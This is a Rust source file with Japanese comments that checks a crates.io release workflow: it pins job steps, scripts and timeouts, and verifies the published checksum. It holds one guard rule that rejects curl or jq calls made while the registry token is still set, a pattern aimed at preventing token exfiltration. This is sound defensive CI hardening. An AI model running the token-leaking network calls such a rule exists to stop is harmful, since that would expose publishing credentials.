/// 位置: 認証ステップの直後で、publish の最後のステップ（照合を別のステップへ分けると、公開のステップの
/// 失敗で照合がスキップされる）。キーは `name`・`env`・`run` だけで、`env` は版・期待値・トークン・
/// `CARGO_TARGET_DIR` の 4 つ（値は所定の式）。
/// 中身: curl・jq・timeout の存在確認と期待値の形式確認 → `if timeout ... cargo publish ...; then publish_rc=0; else publish_rc=$?; fi`
/// （終了コードの保持）→ 直後の `unset CARGO_REGISTRY_TOKEN` → 既公開検証と同じ URL への有界の再試行
/// （最大 15 回・20 秒間隔）→ 未出現（終了コードの非 0 / 0 で分けた「未確認」の固定文）→ cksum の形式確認 →
/// 比較 → 一致時のログ行 → 終了コードが非 0 なら「公開済みだが `cargo publish` は失敗」の固定文で `exit 1`。
/// `run:` 内のトークンの綴りは `unset` の 1 行だけ。版は `unset` より後ろの jq の引数としてだけ使い、::error::
/// 行へ変数を展開しない。cargo の綴りを含む行は `PUBLISH_CARGO_PUBLISH_LINES` と同じ（実行は 1 行）。
fn check_published_digest(contents: &str) -> Result<(), String> {
    const WHAT: &str = "publish の公開と事後照合のステップ";
    let Jobs {
        verify, publish, ..
    } = jobs(contents)?;
    let steps = split_steps(&publish)?;
    let post =
        step_index(&steps, PUBLISH_STEP_NAME).ok_or("publish に公開と事後照合のステップが無い")?;
    let auth = step_index(&steps, "\"auth: crates.io Trusted Publishing\"")
        .ok_or("publish に認証ステップが無い")?;
    if post != auth + 1 || post + 1 != steps.len() {
        return Err(
            "publish の公開と事後照合のステップは認証の直後で、最後のステップでなければならない（照合を別のステップへ分けない）".into(),
        );
    }
    let step = &steps[post];
    let want_env = [
        ("RELEASE_VERSION", "${{ inputs.version }}"),
        ("EXPECTED_CRATE_SHA256", PACKAGE_DIGEST_REF),
        ("CARGO_REGISTRY_TOKEN", "${{ steps.auth.outputs.token }}"),
        (
            "CARGO_TARGET_DIR",
            "${{ runner.temp }}/fandhe-frontend-release-target",
        ),
    ];
    if env_keys(step) != want_env.map(|(k, _)| k) {
        return Err(format!(
            "{WHAT}の `env` が版・期待値・トークン・`CARGO_TARGET_DIR` の 4 つと一致しない: {:?}",
            env_keys(step)
        ));
    }
    for (var, expr) in want_env {
        if nested_value(step, "env", var).as_deref() != Some(expr) {
            return Err(format!("{WHAT}の `env.{var}` が `{expr}` でない"));
        }
    }
    for (k, v) in step_keys(step) {
        if !matches!(k.as_str(), "name" | "env" | "run") {
            return Err(format!("{WHAT}が許可外のキー `{k}: {v}` を持つ"));
        }
    }
    let script = guard_script(step)?;
    require_lines_in_order(
        WHAT,
        &script,
        &[
            "set -euo pipefail",
            "if ! command -v curl >/dev/null 2>&1; then",
            "if ! command -v jq >/dev/null 2>&1; then",
            "if ! command -v timeout >/dev/null 2>&1; then",
            "if [[ ! \"${EXPECTED_CRATE_SHA256}\" =~ ^[0-9a-f]{64}$ ]]; then",
            "URL=\"https://index.crates.io/${INDEX_PATH}\"",
            "if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then",
            "unset CARGO_REGISTRY_TOKEN",
            "published_cksum=\"\"",
            "attempt=1",
            "while [ \"${attempt}\" -le 15 ]; do",
            "if curl --fail --silent --show-error --connect-timeout 10 --max-time 30 -o \"${INDEX_BODY_FILE}\" \"${URL}\"; then",
            "if ! published_cksum=\"$(jq -rs --arg v \"${RELEASE_VERSION}\" '[.[] | select(.vers == $v)] | if length == 0 then \"\" elif length == 1 and (.[0].cksum | type) == \"string\" and (.[0].cksum | length) == 64 and (.[0].cksum | explode | all(.[]; (. >= 48 and . <= 57) or (. >= 97 and . <= 102))) then .[0].cksum else \"invalid\" end' \"${INDEX_BODY_FILE}\")\"; then",
            "if [ -n \"${published_cksum}\" ]; then",
            "break",
            "sleep 20 || true",
            "attempt=$((attempt + 1))",
            "done",
            "if [ -z \"${published_cksum}\" ]; then",
            "if [[ ! \"${published_cksum}\" =~ ^[0-9a-f]{64}$ ]]; then",
            "if [ \"${published_cksum}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then",
            "echo \"release-published-cksum=${published_cksum}\"",
        ],
    )?;
    let lines: Vec<&str> = script
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .collect();
    // 終了コードの保持（素の `cargo publish` は `set -e` で止まり、照合へ進まない）と、その直後の `unset`。
    let c = lines
        .iter()
        .position(|l| *l == PUBLISH_CARGO_PUBLISH_LINES[0])
        .ok_or("publish の公開と事後照合のステップに終了コードを保持する `cargo publish` が無い")?;
    if lines.get(c + 1..c + 6)
        != Some(
            &[
                "publish_rc=0",
                "else",
                "publish_rc=$?",
                "fi",
                "unset CARGO_REGISTRY_TOKEN",
            ][..],
        )
    {
        return Err(format!(
            "{WHAT}で、`cargo publish` の終了コードの保持（`publish_rc`）と直後の `unset CARGO_REGISTRY_TOKEN` が所定の形でない"
        ));
    }
    let unset_at = c + 5;
    // `run:` 内のトークンの綴りは `unset` の 1 行だけ（`unset` の後ろで再び参照しない）。
    let token_uses: Vec<&str> = lines
        .iter()
        .copied()
        .filter(|l| norm(l).contains("cargo_registry_token"))
        .collect();
    if token_uses != ["unset CARGO_REGISTRY_TOKEN"]
        || handles_token(&script.replacen("unset CARGO_REGISTRY_TOKEN", "", 1))
    {
        return Err(format!(
            "{WHAT}の run がトークンを `unset` の 1 行以外で扱っている: {token_uses:?}"
        ));
    }
    // curl・jq を呼ぶ行は `unset` より後ろ（前に置けるのは存在確認とその固定文だけ）。
    for (i, l) in lines.iter().enumerate().take(unset_at) {
        let calls_tool = l
            .split(|ch: char| ch.is_whitespace() || "()\"'`;|&${}<>=/".contains(ch))
            .any(|w| w == "curl" || w == "jq");
        if calls_tool
            && !l.starts_with("if ! command -v ")
            && !l.starts_with("echo \"::error::environment error: ")
        {
            return Err(format!(
                "{WHAT}で、{} 行目が `unset CARGO_REGISTRY_TOKEN` より前に curl・jq を呼んでいる: {l}",
                i + 1
            ));
        }
    }
    // 未出現: 終了コードの非 0 / 0 で分けた「未確認」の固定文のあと `exit 1`。
    let z = lines
        .iter()
        .position(|l| *l == "if [ -z \"${published_cksum}\" ]; then")
        .ok_or("publish の公開と事後照合のステップに未出現の判定が無い")?;
    if lines.get(z + 1..z + 8)
        != Some(
            &[
                "if [ \"${publish_rc}\" -ne 0 ]; then",
                UNCONFIRMED_RC_NONZERO_LINE,
                "else",
                UNCONFIRMED_RC_ZERO_LINE,
                "fi",
                "exit 1",
                "fi",
            ][..],
        )
    {
        return Err(format!(
            "{WHAT}で、版が index に現れないときに公開結果が未確認である旨（終了コードの非 0 / 0 別の固定文）と `exit 1` が所定の形でない"
        ));
    }
    // 末尾: 一致時のログ行の後ろに、終了コードが非 0 なら固定文で `exit 1` する判定がある（これが最後）。
    if lines.len() < 5
        || lines[lines.len() - 5..]
            != [
                "echo \"release-published-cksum=${published_cksum}\"",
                "if [ \"${publish_rc}\" -ne 0 ]; then",
                PUBLISHED_BUT_FAILED_LINE,
                "exit 1",
                "fi",
            ]
    {
        return Err(format!(
            "{WHAT}の末尾が、一致時のログ行と「`cargo publish` は失敗したが照合済みの cksum で公開済み」の固定文での `exit 1` になっていない"
        ));
    }
    if lines.iter().filter(|l| l.contains("publish_rc")).count() != 4 {
        return Err(format!(
            "{WHAT}の `publish_rc` の代入・判定が所定の 4 行でない"
        ));
    }
    if script
        .matches("if [ \"${published_cksum}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then")
        .count()
        != 1
    {
        return Err(format!("{WHAT}の比較がちょうど 1 回でない"));
    }
    // 失敗経路: curl・jq・timeout の欠落・期待値の形式不正・版の未出現・cksum の形式不正・不一致・一致だが
    // `cargo publish` が非 0 の 8 つ（index の解析失敗は止めずに取得し直し、上限に達すれば未出現として止まる）。
    let exits = script.matches("exit 1").count();
    if exits < 8 {
        return Err(format!("{WHAT}の `exit 1` が {exits} 個（8 個以上必要）"));
    }
    if script.matches("exit 0").count() != 0 {
        return Err(format!("{WHAT}に `exit 0` がある"));
    }
    for line in script.lines().filter(|l| l.contains("::error::")) {
        if line.contains("${") {
            return Err(format!("{WHAT}の ::error:: 行に変数展開がある"));
        }
    }
    // 版は `unset` より後ろの jq の引数としてだけ使う（ログ行・::error:: 行へ出さない）。
    let jq_line = "if ! published_cksum=\"$(jq -rs --arg v \"${RELEASE_VERSION}\" '[.[] | select(.vers == $v)] | if length == 0 then \"\" elif length == 1 and (.[0].cksum | type) == \"string\" and (.[0].cksum | length) == 64 and (.[0].cksum | explode | all(.[]; (. >= 48 and . <= 57) or (. >= 97 and . <= 102))) then .[0].cksum else \"invalid\" end' \"${INDEX_BODY_FILE}\")\"; then";
    let version_uses: Vec<(usize, &str)> = lines
        .iter()
        .copied()
        .enumerate()
        .filter(|(_, l)| l.contains("RELEASE_VERSION"))
        .collect();
    if version_uses.len() != 1 || version_uses[0].1 != jq_line || version_uses[0].0 <= unset_at {
        return Err(format!(
            "{WHAT}で `RELEASE_VERSION` を `unset` より後ろの jq の引数以外に使っている: {version_uses:?}"
        ));
    }
    // cargo の綴りを含む行は、終了コードを保持する実行の 1 行と固定文の 3 行だけ。
    // `mentions_cargo` は `::error::cargo` を 1 語とみなすため、`cargo publish` の綴りも合わせて拾う。
    let cargo: Vec<&str> = lines
        .iter()
        .copied()
        .filter(|l| mentions_cargo(l) || l.contains("cargo publish"))
        .collect();
    if cargo != PUBLISH_CARGO_PUBLISH_LINES {
        return Err(format!(
            "{WHAT}の cargo の綴りを含む行が所定の行と一致しない: {cargo:?}"
        ));
    }
    // URL は既公開検証と同じ計算をそのまま使う。
    let v_steps = split_steps(&verify)?;
    let published = step_index(&v_steps, "\"guard: crates.io 既公開バージョンの検証\"")
        .ok_or("verify に既公開検証のステップが無い")?;
    let want = index_url_lines(&guard_script(&v_steps[published])?)
        .ok_or("verify の既公開検証に URL の計算が無い")?;
    let got = index_url_lines(&script).ok_or(format!("{WHAT}に URL の計算が無い"))?;
    if got != want {
        return Err(format!("{WHAT}の URL の計算が既公開検証と一致しない"));
    }
    Ok(())
}

/// 時間の予算で、ステップの上限（`timeout-minutes`）を求めない publish のステップ（codex round 12 の P1）。
/// どちらも bash と coreutils だけでネットワークに出ない検査で（本文は全文固定）、所要は余裕に含める。
/// 承認 SHA の検証は 4 ジョブで、設定の検査は 4 ジョブで同一の本文（`check_config_guard_bodies_identical`）を
/// 共有するため、publish だけに上限を足すことはしない。
const PUBLISH_UNTIMED_STEP_NAMES: [&str; 2] = [
    "\"guard: 承認 SHA（expected_sha）の検証\"",
    "\"guard: Cargo と rustup の設定の検査\"",
];

/// 時間の予算の余裕（秒）。ジョブの準備と後処理（認証 action の post でのトークン失効・checkout の post）と、
/// `PUBLISH_UNTIMED_STEP_NAMES` の 2 ステップに充てる（codex round 12 の P1）。
const PUBLISH_BUDGET_MARGIN_SECS: u64 = 240;

/// release.yml から読み取った publish ジョブの時間の予算（すべて秒）。
#[derive(Debug, PartialEq, Eq)]
struct PublishTimeBudget {
    /// ジョブの `timeout-minutes`。
    job: u64,
    /// 最後のステップより前のステップの `timeout-minutes` の合計。
    pre_steps: u64,
    /// `cargo publish` の上限（`timeout` の第 2 引数）。
    publish: u64,
    /// `timeout --kill-after` の値（上限の後、KILL までの猶予）。
    kill_after: u64,
    /// 事後照合の最悪（回数 × curl の max-time + (回数 - 1) × 間隔）。
    postcheck: u64,
}

impl PublishTimeBudget {
    /// 前段・公開・KILL の猶予・事後照合・余裕の合計。
    fn total(&self) -> u64 {
        self.pre_steps
            + self.publish
            + self.kill_after
            + self.postcheck
            + PUBLISH_BUDGET_MARGIN_SECS
    }
}

/// 正の 10 進整数（先頭の `0` を許さない）。式（`${{ ... }}`）・小数・空は `None`。
fn parse_positive(v: &str) -> Option<u64> {
    if v.is_empty() || v.starts_with('0') || !v.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    v.parse().ok()
}

/// `<正の整数>s` 形式の秒数（`timeout` の引数）。単位なし・`m` 等の別単位・小数は `None`。
fn parse_secs(v: &str) -> Option<u64> {
    v.strip_suffix('s').and_then(parse_positive)
}

/// ステップ直下・ジョブ直下のキー一覧から `timeout-minutes` を取り出す（無ければ `Ok(None)`、2 つ以上・
/// 正の整数でない値は Err）。
fn timeout_minutes(keys: &[(String, String)], what: &str) -> Result<Option<u64>, String> {
    let values: Vec<&str> = keys
        .iter()
        .filter(|(k, _)| k == "timeout-minutes")
        .map(|(_, v)| v.as_str())
        .collect();
    match values[..] {
        [] => Ok(None),
        [v] => parse_positive(v).map(Some).ok_or(format!(
            "{what}の `timeout-minutes` が正の整数でない（式・小数は予算に入れられない）: {v}"
        )),
        _ => Err(format!("{what}に `timeout-minutes` が 2 つ以上ある")),
    }
}

/// trim 後の行のうち、`prefix` で始まり `suffix` で終わる行がちょうど 1 行あり、その間が正の整数であれば値を返す。
fn single_number_between(
    lines: &[&str],
    prefix: &str,
    suffix: &str,
    what: &str,
) -> Result<u64, String> {
    let hits: Vec<&str> = lines
        .iter()
        .copied()
        .filter(|l| l.starts_with(prefix) && l.ends_with(suffix))
        .collect();
    let [line] = hits[..] else {
        return Err(format!(
            "{what}の行（`{prefix}<回数・秒数>{suffix}`）がちょうど 1 行でない: {hits:?}"
        ));
    };
    parse_positive(&line[prefix.len()..line.len() - suffix.len()])
        .ok_or(format!("{what}の値が正の整数でない: {line}"))
}

/// publish ジョブの時間の予算を release.yml から読み取る（codex round 12 の P1）。読み取れない形は 0 とみなさず
/// Err にする（fail-closed）。
fn publish_time_budget(contents: &str) -> Result<PublishTimeBudget, String> {
    const WHAT: &str = "publish の時間の予算";
    let publish = job_text(contents, "publish")?;
    let at = publish
        .find("\n    steps:")
        .ok_or("publish に steps が無い")?;
    let job = timeout_minutes(&job_keys(&publish[..at]), "publish ジョブ")?.ok_or(
        "publish ジョブに `timeout-minutes` が無い（ジョブの上限が無いと予算を確かめられない）",
    )? * 60;
    let steps = split_steps(&publish)?;
    let post =
        step_index(&steps, PUBLISH_STEP_NAME).ok_or("publish に公開と事後照合のステップが無い")?;
    if post + 1 != steps.len() {
        return Err(format!(
            "{WHAT}: 公開と事後照合のステップが最後のステップでない"
        ));
    }
    let mut pre_steps = 0;
    for (i, step) in steps[..post].iter().enumerate() {
        let keys = step_keys(step);
        let name = keys
            .iter()
            .find(|(k, _)| k == "name")
            .map(|(_, v)| v.clone())
            .unwrap_or_default();
        let what = format!("publish の {} 番目のステップ `{name}` ", i + 1);
        match timeout_minutes(&keys, &what)? {
            Some(m) => pre_steps += m * 60,
            None if PUBLISH_UNTIMED_STEP_NAMES.contains(&name.as_str()) => {}
            None => {
                return Err(format!(
                    "{what}に `timeout-minutes` が無い（公開より前のステップに上限が無いと、ジョブの上限を使い切って事後照合へ進めない）"
                ))
            }
        }
    }
    if timeout_minutes(&step_keys(&steps[post]), "公開と事後照合のステップ")?.is_some()
    {
        return Err(format!(
            "{WHAT}: 公開と事後照合のステップが `timeout-minutes` を持つ（ジョブの上限を外側の上限とし、ステップの上限で事後照合を切らない）"
        ));
    }
    let script = guard_script(&steps[post])?;
    let lines: Vec<&str> = script
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .collect();
    // `cargo publish` の起動は `if timeout --kill-after=<秒>s <秒>s cargo publish ...; then` の 1 行だけ。
    let starts: Vec<&str> = lines
        .iter()
        .copied()
        .filter(|l| !l.starts_with("echo") && l.contains("cargo publish"))
        .collect();
    let [start] = starts[..] else {
        return Err(format!(
            "{WHAT}: `cargo publish` を起動する行がちょうど 1 行でない: {starts:?}"
        ));
    };
    let words: Vec<&str> = start.split_whitespace().collect();
    let (publish_secs, kill_after) = match words[..] {
        ["if", "timeout", kill, limit, "cargo", "publish", ..] => (
            parse_secs(limit),
            kill.strip_prefix("--kill-after=").and_then(parse_secs),
        ),
        _ => (None, None),
    };
    let (Some(publish_secs), Some(kill_after)) = (publish_secs, kill_after) else {
        return Err(format!(
            "{WHAT}: `cargo publish` が `timeout --kill-after=<秒>s <秒>s` の上限の下で起動されていない（上限が無いと、公開が長引いたときに事後照合へ進めない）: {start}"
        ));
    };
    // 事後照合の最悪: 回数 × curl の max-time + (回数 - 1) × 間隔（jq と比較は無視できる）。
    let attempts = single_number_between(
        &lines,
        "while [ \"${attempt}\" -le ",
        " ]; do",
        "事後照合の回数",
    )?;
    let last = single_number_between(
        &lines,
        "if [ \"${attempt}\" -lt ",
        " ]; then",
        "事後照合の最後の回の判定",
    )?;
    if last != attempts {
        return Err(format!(
            "{WHAT}: 事後照合の回数（{attempts}）と、最後の回で待たない判定（{last}）が一致しない"
        ));
    }
    let interval = single_number_between(&lines, "sleep ", " || true", "事後照合の間隔")?;
    // curl を呼ぶ行（存在確認とその固定文を除く）。
    let curls: Vec<&str> = lines
        .iter()
        .copied()
        .filter(|l| !l.starts_with("if ! command -v ") && !l.starts_with("echo"))
        .filter(|l| l.split_whitespace().any(|w| w == "curl"))
        .collect();
    let [curl] = curls[..] else {
        return Err(format!(
            "{WHAT}: curl を呼ぶ行がちょうど 1 行でない: {curls:?}"
        ));
    };
    let max_times: Vec<&str> = curl
        .split_whitespace()
        .collect::<Vec<_>>()
        .windows(2)
        .filter(|w| w[0] == "--max-time")
        .map(|w| w[1])
        .collect();
    let [max_time] = max_times[..] else {
        return Err(format!(
            "{WHAT}: curl の `--max-time` がちょうど 1 つでない（1 回の取得に上限が無い）: {curl}"
        ));
    };
    let max_time = parse_positive(max_time).ok_or(format!(
        "{WHAT}: curl の `--max-time` が正の整数でない: {curl}"
    ))?;
    Ok(PublishTimeBudget {
        job,
        pre_steps,
        publish: publish_secs,
        kill_after,
        postcheck: attempts * max_time + (attempts - 1) * interval,
    })
}

/// publish ジョブの時間の予算（codex round 12 の P1、イシュー #3943）。公開より前のステップの上限の合計・
/// `cargo publish` の上限と KILL までの猶予・事後照合の最悪・余裕（`PUBLISH_BUDGET_MARGIN_SECS`）の合計が、
/// ジョブの `timeout-minutes` 以下であること。公開より前のステップは `PUBLISH_UNTIMED_STEP_NAMES` を除いて
/// 上限を持つこと、`cargo publish` が timeout の下で起動されること、最後のステップが上限を持たないことも求める。
/// これで、どのステップが上限に達しても、公開の後なら事後照合までがジョブの上限の中で終わり、公開の前なら
/// 公開せずに止まる。
fn check_publish_time_budget(contents: &str) -> Result<(), String> {
    let b = publish_time_budget(contents)?;
    if b.total() > b.job {
        return Err(format!(
            "publish の時間の予算がジョブの上限を超える: 前段 {} 秒 + cargo publish {} 秒 + kill-after {} 秒 + 事後照合 {} 秒 + 余裕 {PUBLISH_BUDGET_MARGIN_SECS} 秒 = {} 秒 > ジョブの上限 {} 秒",
            b.pre_steps,
            b.publish,
            b.kill_after,
            b.postcheck,
            b.total(),
            b.job
        ));
    }
    Ok(())
}

/// package ジョブのヘッダ（`package:` から `steps:` の直前まで、コメント除去後）の固定内容（イシュー #3943）。
/// OIDC 権限を持たず（`contents: read` のみ）、他ジョブに依存せず、環境の保護を通らない。
/// `outputs.crate_sha256` の書き手はダイジェストステップ（`id: digest`）だけ。
const PACKAGE_JOB_HEADER: &str = "  package:
    name: \"package: cargo package --no-verify (${{ inputs.crate }})\"
    runs-on: ubuntu-latest
    timeout-minutes: 20
    permissions:
      contents: read
    outputs:
      crate_sha256: ${{ steps.digest.outputs.crate_sha256 }}
    env:
      RELEASE_CRATE: ${{ inputs.crate }}
";

/// package ジョブのステップ列の許可リスト（コメント除去後・ステップ名）。
const PACKAGE_STEP_NAMES: [&str; 5] = [
    "\"guard: 承認 SHA（expected_sha）の検証\"",
    "Checkout",
    "\"guard: Cargo と rustup の設定の検査\"",
    "Setup Rust toolchain",
    PACKAGE_DIGEST_NAME,
];

/// package の setup（rustup）ステップ本体（publish と同じ形。エラー文のジョブ名だけが異なる）。
const PACKAGE_SETUP_STEP: &str = r###"      - name: Setup Rust toolchain
        run: |
          set -euo pipefail
          if ! command -v rustup >/dev/null 2>&1 || ! rustup --version >/dev/null 2>&1; then
            echo "::error::environment error: rustup is not available on this runner (not installed or broken). Network installation is intentionally not performed in the release jobs."
            exit 1
          fi
          rustup show
"###;

/// package のダイジェストステップ本体（イシュー #3943）。`--no-verify` の `cargo package` で .crate を作り、
/// sha256 を `crate_sha256` として出力する。ログにも `release-crate-sha256=<値>` の 1 行で出す。
const PACKAGE_DIGEST_STEP: &str = r###"      - name: "package: パッケージのダイジェスト"
        id: digest
        env:
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-package-target
        run: |
          set -euo pipefail
          package_crate() {
            cargo package -p "${RELEASE_CRATE}" --locked --no-verify
            crates=( "${CARGO_TARGET_DIR}/package/${RELEASE_CRATE}-"[0-9]*.crate )
            if [ "${#crates[@]}" -ne 1 ] || [ ! -f "${crates[0]}" ]; then
              echo "::error::expected exactly one packaged .crate file for the release crate."
              exit 1
            fi
            crate_sha256="$(sha256sum -- "${crates[0]}" | cut -d ' ' -f 1)"
            if [[ ! "${crate_sha256}" =~ ^[0-9a-f]{64}$ ]]; then
              echo "::error::the computed package digest is not a 64-character lowercase hexadecimal value."
              exit 1
            fi
          }
          package_crate
          echo "crate_sha256=${crate_sha256}" >> "${GITHUB_OUTPUT}"
          echo "release-crate-sha256=${crate_sha256}"
"###;

/// `PACKAGE_STEP_NAMES` と同じ並びの package ステップ本体。承認 SHA 検証・Checkout・設定検査は
/// publish の定数をそのまま使い、両ジョブで同一であることを構造的に固定する。
const PACKAGE_STEPS: [&str; 5] = [
    PUBLISH_GUARD_STEP,
    PUBLISH_CHECKOUT_STEP,
    PUBLISH_CONFIG_GUARD_STEP,
    PACKAGE_SETUP_STEP,
    PACKAGE_DIGEST_STEP,
];

/// package ジョブのヘッダ（`steps:` より前）が固定内容と完全一致すること。
fn check_package_header(contents: &str) -> Result<(), String> {
    let Jobs { package, .. } = jobs(contents)?;
    check_header("package", &package, PACKAGE_JOB_HEADER)
}

/// ジョブ本文 `job` のヘッダ（`steps:` より前、空行を除く）が `want` と完全一致すること。
fn check_header(name: &str, job: &str, want: &str) -> Result<(), String> {
    let at = job
        .find("\n    steps:")
        .ok_or(format!("{name} に steps が無い"))?;
    let header: String = job[1..at + 1]
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| format!("{l}\n"))
        .collect();
    if header != want {
        return Err(format!(
            "{name} ジョブのヘッダ（`steps:` より前）が固定内容と一致しない: {header:?}"
        ));
    }
    Ok(())
}

/// ジョブ本文 `job` のステップ列が、名前の並び `names` と本体 `bodies` に完全一致すること。
/// どのステップも `if` / `continue-on-error` / 解釈できないキーを持たないことも確かめる。
fn check_step_list(name: &str, job: &str, names: &[&str], bodies: &[&str]) -> Result<(), String> {
    let steps = split_steps(job)?;
    for (i, st) in steps.iter().enumerate() {
        for (k, v) in step_keys(st) {
            if k == "if" || k == "continue-on-error" || k == UNPARSABLE_KEY {
                return Err(format!(
                    "{name} の {} 番目のステップが `{k}: {v}` を持つ（検証ビルドを無効化できる）",
                    i + 1
                ));
            }
        }
    }
    let got: Vec<String> = steps
        .iter()
        .map(|s| {
            step_keys(s)
                .into_iter()
                .find(|(k, _)| k == "name")
                .map(|(_, v)| v)
                .unwrap_or_default()
        })
        .collect();
    if got != names {
        return Err(format!(
            "{name} のステップ名の並びが許可リストと一致しない: {got:?}"
        ));
    }
    for (i, want) in bodies.iter().enumerate() {
        if steps[i] != *want {
            return Err(format!(
                "{name} のステップ `{}` の本文が固定内容と一致しない",
                got[i]
            ));
        }
    }
    Ok(())
}

/// package ジョブのステップ列の全文固定（イシュー #3943）。ダイジェストを確定するジョブのため、
/// ステップの追加・削除・並べ替えと各ステップ本体の変更（ビルドを伴うコマンドの追加を含む）を拒否する。
fn check_package_steps(contents: &str) -> Result<(), String> {
    let Jobs { package, .. } = jobs(contents)?;
    check_step_list("package", &package, &PACKAGE_STEP_NAMES, &PACKAGE_STEPS)
}

/// verify ジョブのヘッダ（`verify:` から `steps:` の直前まで、コメント除去後）の固定内容。
/// verify の dry-run は publish の前提となる事前検証のため、verify が
/// 条件付き実行・失敗無視・matrix 化されないよう `if` / `continue-on-error` / `strategy` を含め固定する。
/// イシュー #3943・codex round 8 の P1: package の出力を使わないため他ジョブに依存しない（`needs` を持たず
/// package と並行して走る）。ジョブ出力（`outputs`）は持たない。
const VERIFY_JOB_HEADER: &str = "  verify:
    name: \"verify: guards + cargo publish --dry-run (${{ inputs.crate }})\"
    runs-on: ubuntu-latest
    timeout-minutes: 30
    env:
      RELEASE_CRATE: ${{ inputs.crate }}
";

/// verify ジョブのステップ列の許可リスト（コメント除去後・ステップ名）。
const VERIFY_STEP_NAMES: [&str; 9] = [
    r#""guard: 承認 SHA（expected_sha）の検証""#,
    r#"Checkout"#,
    r#""guard: Cargo と rustup の設定の検査""#,
    r#"Setup Rust toolchain"#,
    r#""guard: 入力バージョン形式の検証""#,
    r#""guard: Cargo.toml バージョン一致の検証""#,
    r#""guard: crates.io 既公開バージョンの検証""#,
    r#""verify: cargo package --list""#,
    r#""verify: cargo publish --dry-run""#,
];

/// verify 先頭の guard ステップ本体（publish の guard と同一。トークンや checkout より前に承認 SHA を検証する）。
const VERIFY_GUARD_SHA_STEP: &str = r###"      - name: "guard: 承認 SHA（expected_sha）の検証"
        shell: bash
        env:
          RELEASE_MODE: ${{ inputs.mode }}
          RELEASE_EXPECTED_SHA: ${{ inputs.expected_sha }}
          RELEASE_RUN_SHA: ${{ github.sha }}
        run: |
          set -euo pipefail
          if [ "${RELEASE_MODE}" = "publish" ] && [ -z "${RELEASE_EXPECTED_SHA}" ]; then
            echo "::error::expected_sha is required when mode is publish."
            exit 1
          fi
          if [ -n "${RELEASE_EXPECTED_SHA}" ]; then
            if [[ ! "${RELEASE_EXPECTED_SHA}" =~ ^[0-9a-f]{40}$ ]]; then
              echo "::error::expected_sha must be a 40-character lowercase hexadecimal commit SHA."
              exit 1
            fi
            if [ "${RELEASE_EXPECTED_SHA}" != "${RELEASE_RUN_SHA}" ]; then
              echo "::error::expected_sha does not match the commit this workflow run resolved (github.sha). The branch may have advanced after the SHA was approved."
              exit 1
            fi
          fi
"###;

/// verify の checkout ステップ本体（`ref` を持たず、publish が Checkout する `github.sha` と同一）。
const VERIFY_CHECKOUT_STEP: &str = r###"      - name: Checkout
        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          submodules: false
          persist-credentials: false
"###;

/// verify の setup（rustup）ステップ本体。publish は `--no-verify` で verify の検証結果に依存するため、
/// verify でも可変参照の action を実行せず、publish と同じく runner 標準の rustup を直接呼ぶ（イシュー #3925 の方式）。
const VERIFY_SETUP_STEP: &str = r###"      - name: Setup Rust toolchain
        run: |
          set -euo pipefail
          if ! command -v rustup >/dev/null 2>&1 || ! rustup --version >/dev/null 2>&1; then
            echo "::error::environment error: rustup is not available on this runner (not installed or broken). Network installation is intentionally not performed in the release jobs."
            exit 1
          fi
          rustup show
"###;

/// verify の入力バージョン形式の guard ステップ本体。
const VERIFY_GUARD_VERSION_FORMAT_STEP: &str = r###"      - name: "guard: 入力バージョン形式の検証"
        shell: bash
        env:
          RELEASE_VERSION: ${{ inputs.version }}
        run: |
          set -euo pipefail
          export LC_ALL=C
          semver_re='^[0-9]+\.[0-9]+\.[0-9]+(-[0-9A-Za-z.-]+)?(\+[0-9A-Za-z.-]+)?$'
          if [[ ! "${RELEASE_VERSION}" =~ ${semver_re} ]]; then
            echo "::error::invalid version format (expected X.Y.Z with optional -pre and +build parts on a single line, e.g. 0.1.1)."
            exit 1
          fi
"###;

/// verify の Cargo.toml バージョン一致の guard ステップ本体。
const VERIFY_GUARD_CARGO_VERSION_STEP: &str = r###"      - name: "guard: Cargo.toml バージョン一致の検証"
        env:
          RELEASE_VERSION: ${{ inputs.version }}
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target
        run: |
          set -euo pipefail
          PKGID="$(cargo pkgid -p "${RELEASE_CRATE}" --locked)"
          CARGO_VERSION="${PKGID##*#}"
          CARGO_VERSION="${CARGO_VERSION##*@}"
          if [ "${CARGO_VERSION}" != "${RELEASE_VERSION}" ]; then
            echo "::error::version mismatch: Cargo.toml has '${CARGO_VERSION}' but input version is '${RELEASE_VERSION}'. Update Cargo.toml's version or correct the workflow input."
            exit 1
          fi
"###;

/// verify の crates.io 既公開バージョンの guard ステップ本体。
const VERIFY_GUARD_PUBLISHED_STEP: &str = r###"      - name: "guard: crates.io 既公開バージョンの検証"
        env:
          RELEASE_VERSION: ${{ inputs.version }}
        run: |
          set -euo pipefail
          if ! command -v curl >/dev/null 2>&1; then
            echo "::error::environment error: curl is not available on this runner. Install curl or use a runner image with curl preinstalled."
            exit 1
          fi
          CRATE="${RELEASE_CRATE}"
          LEN=${#CRATE}
          if [ "${LEN}" -le 2 ]; then
            INDEX_PATH="${LEN}/${CRATE}"
          elif [ "${LEN}" -eq 3 ]; then
            INDEX_PATH="3/${CRATE:0:1}/${CRATE}"
          else
            INDEX_PATH="${CRATE:0:2}/${CRATE:2:2}/${CRATE}"
          fi
          URL="https://index.crates.io/${INDEX_PATH}"
          INDEX_BODY_FILE="$(mktemp "${RUNNER_TEMP:-/tmp}/release-index-body.XXXXXX.json")"
          trap 'rm -f "${INDEX_BODY_FILE}"' EXIT
          set +e
          HTTP_STATUS="$(curl -sS -o "${INDEX_BODY_FILE}" -w '%{http_code}' "${URL}")"
          CURL_EXIT=$?
          set -e
          if [ "${CURL_EXIT}" -ne 0 ]; then
            echo "::error::failed to reach crates.io sparse index (${URL}, curl exit=${CURL_EXIT}). Check network reachability to crates.io."
            exit 1
          fi
          if [ "${HTTP_STATUS}" = "404" ]; then
            echo "crate '${RELEASE_CRATE}' is not yet published on crates.io; continuing."
